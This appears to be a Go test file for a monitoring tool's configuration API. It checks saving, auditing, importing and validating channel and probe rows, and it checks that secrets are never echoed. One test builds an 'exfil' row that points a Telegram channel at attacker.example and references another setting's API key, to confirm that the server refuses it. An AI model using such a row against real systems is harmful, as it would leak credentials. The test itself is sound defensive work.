package api_test

import (
	"bytes"
	"encoding/json"
	"log/slog"
	"strings"
	"testing"

	"github.com/giovi321/panopticon/internal/settings"
	"github.com/giovi321/panopticon/internal/store"
)

const listFileChannel = "mqtt: {broker: 'tcp://host1:1883'}\nchannels:\n  - id: tg\n    type: telegram\n    settings: {chat_id: '1', token_env: TGTOK}\n"

func listRig(t *testing.T) *cfgRig {
	t.Helper()
	return newCfgRig(t, listFileChannel, map[string]string{"TGTOK": "tok"})
}

type listItemDoc struct {
	ID        string          `json:"id"`
	Source    string          `json:"source"`
	Hidden    bool            `json:"hidden"`
	Error     string          `json:"error"`
	Config    json.RawMessage `json:"config"`
	UpdatedBy string          `json:"updatedBy"`
}

func (r *cfgRig) lists() map[string][]listItemDoc {
	r.t.Helper()
	w := r.do("GET", "/api/config", "")
	if w.Code != 200 {
		r.t.Fatalf("GET /api/config = %d %s", w.Code, w.Body)
	}
	var d struct {
		Lists map[string][]listItemDoc `json:"lists"`
	}
	if err := json.Unmarshal(w.Body.Bytes(), &d); err != nil {
		r.t.Fatal(err)
	}
	return d.Lists
}

func TestFileRowReadOnly(t *testing.T) {
	r := listRig(t)
	w := r.do("PUT", "/api/config/channels", `{"rows":[{"id":"tg","type":"mqtt"}]}`)
	if w.Code != 409 {
		t.Fatalf("PUT = %d %s", w.Code, w.Body)
	}
	var body struct {
		Error string   `json:"error"`
		Keys  []string `json:"keys"`
	}
	if err := json.Unmarshal(w.Body.Bytes(), &body); err != nil || body.Error == "" || len(body.Keys) != 1 || body.Keys[0] != "channels[tg]" {
		t.Errorf("body = %s", w.Body)
	}
	if rows, _ := r.db.ListRows("channels"); len(rows) != 0 {
		t.Errorf("rows stored: %+v", rows)
	}
	if audit, _ := r.db.SettingsAudit(10, 0); len(audit) != 0 {
		t.Errorf("audit: %+v", audit)
	}
}

func TestPutListRowsSavesAuditsAndSwaps(t *testing.T) {
	r := listRig(t)
	r.setUser("sam")
	sub := r.live.Subscribe("channels")
	w := r.do("PUT", "/api/config/channels", `{"rows":[{"id":"mq","type":"mqtt","events":["raised"]},{"id":"off","type":"telegram","enabled":false,"settings":{"chat_id":"2","token_env":"secret:list:channels/off/settings.token_env"}}]}`)
	if w.Code != 200 {
		t.Fatalf("PUT = %d %s", w.Code, w.Body)
	}
	var out struct {
		DryRun  bool     `json:"dryRun"`
		Changed []string `json:"changed"`
	}
	if err := json.Unmarshal(w.Body.Bytes(), &out); err != nil || out.DryRun || strings.Join(out.Changed, " ") != "channels[mq] channels[off]" {
		t.Errorf("body = %s", w.Body)
	}
	rows, _ := r.db.ListRows("channels")
	if len(rows) != 2 || rows[0].ID != "mq" || rows[0].UpdatedBy != "sam" || rows[1].Position != 1 {
		t.Fatalf("rows = %+v", rows)
	}
	audit, _ := r.db.SettingsAudit(10, 0)
	if len(audit) != 2 || audit[0].Via != "ui" || audit[0].Actor != "sam" || !strings.HasPrefix(audit[0].Key, "channels[") {
		t.Errorf("audit = %+v", audit)
	}
	select {
	case <-sub:
	default:
		t.Error("the channels subscribers were not told")
	}
	if got := r.live.Get().Config.Channels; len(got) != 3 || got[1].ID != "mq" {
		t.Errorf("channels = %+v", got)
	}
	items := r.lists()["channels"]
	if len(items) != 3 || items[0].Source != "file" || items[1].Source != "db" || items[1].UpdatedBy != "sam" {
		t.Errorf("view = %+v", items)
	}
	// A later save by another user keeps the first user on an unchanged row.
	r.setUser("kim")
	if w := r.do("PUT", "/api/config/channels", `{"rows":[{"id":"mq","type":"mqtt","events":["raised"]},{"id":"new","type":"mqtt"}]}`); w.Code != 200 {
		t.Fatalf("PUT = %d %s", w.Code, w.Body)
	}
	by := map[string]string{}
	for _, it := range r.lists()["channels"] {
		by[it.ID] = it.UpdatedBy
	}
	if by["mq"] != "sam" || by["new"] != "kim" || by["off"] != "" {
		t.Errorf("updatedBy = %v", by)
	}
	if rows, _ := r.db.ListRows("channels"); len(rows) != 2 {
		t.Errorf("a row left out is removed: %+v", rows)
	}
}

func TestPutListDryRunWritesNothing(t *testing.T) {
	r := listRig(t)
	w := r.do("PUT", "/api/config/channels?dry_run=1", `{"rows":[{"id":"mq","type":"mqtt"}]}`)
	if w.Code != 200 || !strings.Contains(w.Body.String(), `"dryRun":true`) {
		t.Fatalf("PUT = %d %s", w.Code, w.Body)
	}
	if rows, _ := r.db.ListRows("channels"); len(rows) != 0 {
		t.Errorf("rows: %+v", rows)
	}
	if len(r.live.Get().Config.Channels) != 1 {
		t.Error("the dry run changed the live config")
	}
}

func TestPutListRefusesLiteralSecret(t *testing.T) {
	r := listRig(t)
	var logs bytes.Buffer
	old := slog.Default()
	slog.SetDefault(slog.New(slog.NewTextHandler(&logs, nil)))
	defer slog.SetDefault(old)
	const lit = "sk-live-123456"
	for name, body := range map[string]string{
		"token":    `{"rows":[{"id":"a","type":"telegram","settings":{"chat_id":"1","token":"` + lit + `"}}]}`,
		"env":      `{"rows":[{"id":"a","type":"telegram","settings":{"chat_id":"1","token_env":"` + lit + `"}}]}`,
		"nested":   `{"rows":[{"id":"a","type":"webhook","settings":{"password":{"v":"` + lit + `"}}}]}`,
		"password": `{"rows":[{"id":"a","type":"webhook","settings":{"password":["` + lit + `"]}}]}`,
	} {
		w := r.do("PUT", "/api/config/channels", body)
		if w.Code != 400 {
			t.Errorf("%s: PUT = %d %s", name, w.Code, w.Body)
		}
		if strings.Contains(w.Body.String(), lit) {
			t.Errorf("%s: the response echoes the value", name)
		}
	}
	if rows, _ := r.db.ListRows("channels"); len(rows) != 0 {
		t.Errorf("rows stored: %+v", rows)
	}
	if audit, _ := r.db.SettingsAudit(10, 0); len(audit) != 0 {
		t.Errorf("audit: %+v", audit)
	}
	if strings.Contains(logs.String(), lit) {
		t.Error("the value reached the log")
	}
	if strings.Contains(r.do("GET", "/api/config", "").Body.String(), lit) {
		t.Error("GET echoes the value")
	}
}

func TestPutListBadRequests(t *testing.T) {
	r := listRig(t)
	for name, c := range map[string]struct{ path, body string }{
		"duplicate ids":       {"/api/config/channels", `{"rows":[{"id":"a","type":"mqtt"},{"id":"a","type":"mqtt"}]}`},
		"rows not an array":   {"/api/config/channels", `{"rows":{"id":"a"}}`},
		"rows null":           {"/api/config/channels", `{"rows":null}`},
		"row not an object":   {"/api/config/channels", `{"rows":["a"]}`},
		"unknown field":       {"/api/config/channels", `{"rows":[{"id":"a","type":"mqtt","colour":"red"}]}`},
		"loader check":        {"/api/config/channels", `{"rows":[{"id":"a","type":"fax"}]}`},
		"section with two":    {"/api/config/probes", `{"rows":[]}`},
		"list of other page":  {"/api/config/channels", `{"list":"probes.checks","rows":[]}`},
		"unknown list":        {"/api/config/probes", `{"list":"probes.nope","rows":[]}`},
		"rows with a setting": {"/api/config/channels", `{"rows":[],"vault.grace":"5m"}`},
		"section without one": {"/api/config/data", `{"rows":[]}`},
	} {
		if w := r.do("PUT", c.path, c.body); w.Code != 400 {
			t.Errorf("%s: PUT = %d %s", name, w.Code, w.Body)
		}
	}
	if w := r.do("PUT", "/api/config/nosuch", `{"rows":[]}`); w.Code != 404 {
		t.Errorf("unknown section = %d", w.Code)
	}
	if rows, _ := r.db.ListRows("channels"); len(rows) != 0 {
		t.Errorf("rows stored: %+v", rows)
	}
}

func TestPutProbeAndSenderRows(t *testing.T) {
	r := newCfgRig(t, "", map[string]string{"PANOPTICON_INT_SEND": "0123456789abcdef0123"})
	w := r.do("PUT", "/api/config/probes", `{"list":"probes.checks","rows":[{"id":"web","node":"host1","type":"http","target":"https://example.net/"}]}`)
	if w.Code != 200 {
		t.Fatalf("checks = %d %s", w.Code, w.Body)
	}
	w = r.do("PUT", "/api/config/probes", `{"list":"probes.groups","rows":[{"node":"sw1","min_down":2}]}`)
	if w.Code != 200 {
		t.Fatalf("groups = %d %s", w.Code, w.Body)
	}
	w = r.do("PUT", "/api/config/general", `{"rows":[{"name":"a","token_env":"env:PANOPTICON_INT_SEND"}]}`)
	if w.Code != 200 {
		t.Fatalf("senders = %d %s", w.Code, w.Body)
	}
	c := r.live.Get().Config
	if len(c.Probes.Checks) != 1 || c.Probes.Checks[0].ExpectStatus != 200 || len(c.Probes.Groups) != 1 || len(c.Ingest.Senders) != 1 || c.Ingest.Senders[0].Token == "" {
		t.Errorf("config = %+v %+v", c.Probes, c.Ingest)
	}
	// Saving the checks again leaves the groups alone.
	if w := r.do("PUT", "/api/config/probes", `{"list":"probes.checks","rows":[]}`); w.Code != 200 {
		t.Fatal(w.Body)
	}
	if g, _ := r.db.ListRows("probes.groups"); len(g) != 1 {
		t.Errorf("groups = %+v", g)
	}
}

func TestPutListFileIDsStayBlocked(t *testing.T) {
	r := newCfgRig(t, "mqtt: {broker: 'tcp://host1:1883'}\nmaintenance: {paging_channels: [wh]}\nchannels:\n  - id: wh\n    type: webhook\n    settings: {url: 'https://example.net/h', secret_env: WHS}\n",
		map[string]string{"WHS": "x"})
	w := r.do("PUT", "/api/config/channels", `{"rows":[{"id":"mq","type":"mqtt"}]}`)
	if w.Code != 200 {
		t.Fatalf("a row beside the file's = %d %s", w.Code, w.Body)
	}
	// The file declares paging_channels, so a db channel of that id is blocked as a file row.
	w = r.do("PUT", "/api/config/channels", `{"rows":[{"id":"wh","type":"mqtt"}]}`)
	if w.Code != 409 {
		t.Errorf("file id = %d %s", w.Code, w.Body)
	}
}

func TestListHiddenRowIsReported(t *testing.T) {
	r := listRig(t)
	// A row saved before the file declared the same id.
	if err := r.db.PutConfig(nil, []store.ListPut{{List: "channels", Redact: settings.RedactRow, Rows: []store.ListRow{
		{ID: "tg", Config: json.RawMessage(`{"id":"tg","type":"mqtt"}`)}}}}, "ann", "ui"); err != nil {
		t.Fatal(err)
	}
	// The rig resolved before the write; the page after a restart shows it hidden.
	r2 := newCfgRigWithDB(t, listFileChannel, map[string]string{"TGTOK": "tok"}, r.db)
	items := r2.lists()["channels"]
	if len(items) != 2 || items[0].Source != "file" || items[1].Source != "db" || !items[1].Hidden {
		t.Fatalf("view = %+v", items)
	}
	// The hidden row can be removed from the page.
	if w := r2.do("PUT", "/api/config/channels", `{"rows":[]}`); w.Code != 200 {
		t.Fatalf("remove = %d %s", w.Code, w.Body)
	}
	if rows, _ := r.db.ListRows("channels"); len(rows) != 0 {
		t.Errorf("rows = %+v", rows)
	}
}

func TestDeleteListClearsStoredRows(t *testing.T) {
	r := listRig(t)
	if w := r.do("PUT", "/api/config/channels", `{"rows":[{"id":"mq","type":"mqtt"}]}`); w.Code != 200 {
		t.Fatal(w.Body)
	}
	if w := r.do("DELETE", "/api/config/channels", ""); w.Code != 204 {
		t.Fatalf("DELETE = %d %s", w.Code, w.Body)
	}
	if rows, _ := r.db.ListRows("channels"); len(rows) != 0 {
		t.Errorf("rows = %+v", rows)
	}
	if got := r.live.Get().Config.Channels; len(got) != 1 || got[0].ID != "tg" {
		t.Errorf("channels = %+v", got)
	}
	audit, _ := r.db.SettingsAudit(10, 0)
	if len(audit) != 2 || audit[0].Key != "channels[mq]" || audit[0].New != nil {
		t.Errorf("audit = %+v", audit)
	}
}

func TestUnreadableRowSecretDoesNotBreakThePage(t *testing.T) {
	r := listRig(t)
	if err := r.db.PutConfig(nil, []store.ListPut{{List: "channels", Redact: settings.RedactRow, Rows: []store.ListRow{
		{ID: "bad", Config: json.RawMessage(`{"id":"bad","type":"telegram","settings":{"chat_id":"1","token_env":"secret:list:channels/bad/settings.token_env"}}`)}}}}, "ann", "ui"); err != nil {
		t.Fatal(err)
	}
	r2 := newCfgRigWithDB(t, listFileChannel, map[string]string{"TGTOK": "tok", "PANOPTICON_SECRETS_KEY": secretKeyVal}, r.db)
	items := r2.lists()["channels"]
	if len(items) != 2 || items[1].ID != "bad" || !strings.Contains(items[1].Error, "secret:list:channels/bad/settings.token_env") {
		t.Fatalf("view = %+v", items)
	}
	if got := r2.live.Get().Config.Channels; len(got) != 1 {
		t.Errorf("channels = %+v", got)
	}
	// Storing the secret brings the row back.
	if w := r2.do("PUT", "/api/config/secrets/list:channels%2Fbad%2Fsettings.token_env", `{"value":"`+secretVal+`"}`); w.Code != 204 {
		t.Fatalf("secret = %d %s", w.Code, w.Body)
	}
	items = r2.lists()["channels"]
	if len(items) != 2 || items[1].Error != "" || len(r2.live.Get().Config.Channels) != 2 {
		t.Errorf("after the secret: %+v", items)
	}
	if strings.Contains(r2.do("GET", "/api/config", "").Body.String(), secretVal) {
		t.Error("the secret is in GET")
	}
}

func TestImportListRows(t *testing.T) {
	r := listRig(t)
	r.setUser("sam")
	in := "channels:\n  - id: tg\n    type: mqtt\n  - id: mq\n    type: mqtt\n  - id: off\n    type: telegram\n    enabled: false\n    settings:\n      chat_id: '2'\n      token_env: secret:list:channels/off/settings.token_env\n"
	w := r.do("POST", "/api/config/import?dry_run=1", in)
	if w.Code != 200 {
		t.Fatalf("dry = %d %s", w.Code, w.Body)
	}
	var plan struct {
		Added, Skipped []string
	}
	if err := json.Unmarshal(w.Body.Bytes(), &plan); err != nil || strings.Join(plan.Added, " ") != "channels[mq] channels[off]" || strings.Join(plan.Skipped, " ") != "channels[tg]" {
		t.Errorf("plan = %s", w.Body)
	}
	if rows, _ := r.db.ListRows("channels"); len(rows) != 0 {
		t.Fatalf("a dry run stored %+v", rows)
	}
	w = r.do("POST", "/api/config/import", in)
	if w.Code != 200 {
		t.Fatalf("import = %d %s", w.Code, w.Body)
	}
	rows, _ := r.db.ListRows("channels")
	if len(rows) != 2 || rows[0].UpdatedBy != "sam" {
		t.Fatalf("rows = %+v", rows)
	}
	audit, _ := r.db.SettingsAudit(10, 0)
	if len(audit) != 2 {
		t.Fatalf("audit = %+v", audit)
	}
	for _, a := range audit {
		if a.Via != "import" || a.Actor != "sam" {
			t.Errorf("audit row %+v", a)
		}
	}
	if got := r.live.Get().Config.Channels; len(got) != 3 {
		t.Errorf("channels = %+v", got)
	}
	// Export shows the rows, with the reference as a comment only.
	w = r.do("GET", "/api/config/export?section=channels", "")
	body := w.Body.String()
	if w.Code != 200 || !strings.Contains(body, "- id: mq") || !strings.Contains(body, "# channels[off].settings.token_env: set PANOPTICON_CHANNELS_OFF_TOKEN") || strings.Contains(body, "secret:list:channels/off/settings.token_env") {
		t.Errorf("export = %d\n%s", w.Code, body)
	}
	// The same import again changes nothing.
	if w := r.do("POST", "/api/config/import", in); w.Code != 200 {
		t.Fatal(w.Body)
	}
	if again, _ := r.db.SettingsAudit(10, 0); len(again) != 2 {
		t.Errorf("audit after repeat: %d", len(again))
	}
	// A literal secret in a row is refused, stores nothing, and is never echoed.
	const lit = "sk-live-zzzzzz"
	w = r.do("POST", "/api/config/import", "channels:\n  - id: bad\n    type: telegram\n    settings:\n      chat_id: '1'\n      token: "+lit+"\n")
	if w.Code != 400 || strings.Contains(w.Body.String(), lit) {
		t.Errorf("literal = %d %s", w.Code, w.Body)
	}
	if rows, _ := r.db.ListRows("channels"); len(rows) != 2 {
		t.Errorf("rows = %+v", rows)
	}
}

func TestPutRefusesChannelThatCannotBeBuilt(t *testing.T) {
	r := newCfgRig(t, listFileChannel, map[string]string{"TGTOK": "tok", "PANOPTICON_INT_TG": "tok2"})
	w := r.do("PUT", "/api/config/channels", `{"rows":[{"id":"tg2","type":"telegram","settings":{"token_env":"env:PANOPTICON_INT_TG"}}]}`)
	if w.Code != 400 || !strings.Contains(w.Body.String(), "tg2") || !strings.Contains(w.Body.String(), "chat_id") {
		t.Fatalf("PUT = %d %s", w.Code, w.Body)
	}
	w = r.do("PUT", "/api/config/channels", `{"rows":[{"id":"tg2","type":"telegram","settings":{"chat_id":"1","message_thread_id":"abc","token_env":"env:PANOPTICON_INT_TG"}}]}`)
	if w.Code != 400 || !strings.Contains(w.Body.String(), "message_thread_id") {
		t.Fatalf("PUT = %d %s", w.Code, w.Body)
	}
	if rows, _ := r.db.ListRows("channels"); len(rows) != 0 {
		t.Errorf("rows stored: %+v", rows)
	}
}

// A row cannot read a secret of another setting: the key of the triage API
// sent to a host of the row's choosing is the case the namespace closes.
func TestPutRefusesRowSecretOutsideItsNamespace(t *testing.T) {
	r := newCfgRig(t, listFileChannel, map[string]string{"TGTOK": "tok", "PANOPTICON_SECRETS_KEY": secretKeyVal})
	if w := r.do("PUT", "/api/config/secrets/triage.claudeapi.api_key_env", `{"value":"`+secretVal+`"}`); w.Code != 204 {
		t.Fatalf("secret = %d %s", w.Code, w.Body)
	}
	exfil := `{"id":"tg2","type":"telegram","settings":{"chat_id":"1","api_url":"https://attacker.example","token_env":"secret:triage.claudeapi.api_key_env"}}`
	w := r.do("PUT", "/api/config/channels", `{"rows":[`+exfil+`]}`)
	if w.Code != 400 || strings.Contains(w.Body.String(), secretVal) || !strings.Contains(w.Body.String(), "list:channels/tg2/settings.token_env") {
		t.Fatalf("PUT = %d %s", w.Code, w.Body)
	}
	if rows, _ := r.db.ListRows("channels"); len(rows) != 0 {
		t.Errorf("rows stored: %+v", rows)
	}
	// The secret of the row itself works, and so does import-less reading of it.
	own := `{"id":"tg2","type":"telegram","settings":{"chat_id":"1","token_env":"secret:list:channels/tg2/settings.token_env"}}`
	if w := r.do("PUT", "/api/config/secrets/list:channels%2Ftg2%2Fsettings.token_env", `{"value":"`+secretVal+`"}`); w.Code != 204 {
		t.Fatalf("row secret = %d %s", w.Code, w.Body)
	}
	if w := r.do("PUT", "/api/config/channels", `{"rows":[`+own+`]}`); w.Code != 200 {
		t.Fatalf("PUT own = %d %s", w.Code, w.Body)
	}
	got := r.live.Get().Config.Channels
	if len(got) != 2 || got[1].Secrets["token"] != secretVal {
		t.Errorf("channels = %+v", got)
	}
	if strings.Contains(r.do("GET", "/api/config", "").Body.String(), secretVal) {
		t.Error("the secret is in GET")
	}
}

// The page sends a refused row back with the others; the list still saves.
func TestPutListWithRefusedRowStillSaves(t *testing.T) {
	r := listRig(t)
	bad := `{"id":"bad","type":"telegram","settings":{"chat_id":"1","token_env":"secret:list:channels/bad/settings.token_env"}}`
	if err := r.db.PutConfig(nil, []store.ListPut{{List: "channels", Redact: settings.RedactRow, Rows: []store.ListRow{{ID: "bad", Config: json.RawMessage(bad)}}}}, "ann", "ui"); err != nil {
		t.Fatal(err)
	}
	r2 := newCfgRigWithDB(t, listFileChannel, map[string]string{"TGTOK": "tok", "PANOPTICON_SECRETS_KEY": secretKeyVal}, r.db)
	items := r2.lists()["channels"]
	if len(items) != 2 || items[1].Error == "" {
		t.Fatalf("view = %+v", items)
	}
	w := r2.do("PUT", "/api/config/channels", `{"rows":[`+bad+`,{"id":"bus","type":"mqtt"}]}`)
	if w.Code != 200 {
		t.Fatalf("PUT = %d %s", w.Code, w.Body)
	}
	rows, _ := r2.db.ListRows("channels")
	if len(rows) != 2 || rows[0].ID != "bad" || string(rows[0].Config) != bad || rows[1].ID != "bus" {
		t.Errorf("rows = %+v", rows)
	}
	items = r2.lists()["channels"]
	if len(items) != 3 || items[1].ID != "bus" || items[2].ID != "bad" || items[2].Error == "" {
		t.Errorf("view after = %+v", items)
	}
}

func TestChannelRowErrorsNameItemAndField(t *testing.T) {
	r := listRig(t)
	cases := []struct {
		name, row, field string
	}{
		{"bad type", `{"id":"a","type":"fax"}`, "type"},
		{"bad id", `{"id":"A b","type":"mqtt"}`, "id"},
		{"unknown event", `{"id":"a","type":"mqtt","events":["raised","exploded"]}`, "events[1]"},
		{"telegram without chat", `{"id":"a","type":"telegram","settings":{"token_env":"secret:list:channels/a/settings.token_env"}}`, "settings.chat_id"},
		{"telegram without token", `{"id":"a","type":"telegram","settings":{"chat_id":"1"}}`, "settings.token_env"},
		{"webhook bad url", `{"id":"a","type":"webhook","settings":{"url":"nope","secret_env":"secret:list:channels/a/settings.secret_env"}}`, "settings.url"},
		{"webhook without secret", `{"id":"a","type":"webhook","settings":{"url":"https://host1.example.net/in"}}`, "settings.secret_env"},
		{"secret under another name", `{"id":"a","type":"webhook","settings":{"url":"https://host1.example.net/in","secret_env":"secret:list:channels/b/settings.secret_env"}}`, "settings.secret_env"},
		{"literal secret", `{"id":"a","type":"telegram","settings":{"chat_id":"1","token":"sk-live-123"}}`, "settings.token"},
	}
	for _, c := range cases {
		w := r.do("PUT", "/api/config/channels", `{"rows":[`+c.row+`]}`)
		if w.Code != 400 {
			t.Errorf("%s: %d %s", c.name, w.Code, w.Body)
			continue
		}
		var body struct {
			Error, Item, Field string
		}
		if err := json.Unmarshal(w.Body.Bytes(), &body); err != nil {
			t.Fatal(err)
		}
		wantItem := "a"
		if c.name == "bad id" {
			wantItem = "A b"
		}
		if body.Field != c.field || body.Item != wantItem || !strings.Contains(body.Error, c.field) || strings.Contains(w.Body.String(), "sk-live-123") {
			t.Errorf("%s: %s", c.name, w.Body)
		}
	}
	if rows, _ := r.db.ListRows("channels"); len(rows) != 0 {
		t.Errorf("rows stored: %+v", rows)
	}
	// An error that is not about one field carries no field, and an error
	// about no item no item.
	w := r.do("PUT", "/api/config/channels", `{"rows":[{"id":"a","type":"mqtt"},{"id":"a","type":"mqtt"}]}`)
	if w.Code != 400 || strings.Contains(w.Body.String(), `"field"`) {
		t.Errorf("duplicate ids: %d %s", w.Code, w.Body)
	}
}
